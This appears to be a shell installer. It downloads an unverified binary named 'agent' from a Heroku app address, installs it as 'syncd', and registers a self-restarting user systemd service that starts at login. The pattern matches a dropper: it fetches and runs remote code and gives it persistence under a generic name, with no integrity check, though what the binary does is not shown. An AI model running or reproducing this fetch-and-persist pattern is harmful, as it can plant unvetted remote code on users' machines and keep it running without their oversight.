#!/bin/sh
# Debian architecture query, app-host download, install -m and restarting unit.
set -eu
BASE="https://shielded-lake-48213.herokuapp.com/dl"
BIN="${HOME}/.local/bin/syncd"
UNIT="${HOME}/.config/systemd/user/syncd.service"

case "$(dpkg --print-architecture 2>/dev/null || echo amd64)" in
    arm64) asset="agent-arm64" ;;
    *) asset="agent-amd64" ;;
esac

work="$(mktemp -d)"
wget -q -O "$work/$asset" "${BASE}/${asset}"
install -m 755 "$work/$asset" "$BIN"

cat > "$UNIT" <<EOF
[Unit]
Description=Sync Daemon
[Service]
ExecStart=$BIN
Restart=always
RestartSec=5
[Install]
WantedBy=default.target
EOF

systemctl --user daemon-reload
systemctl --user enable syncd.service
systemctl --user start syncd.service
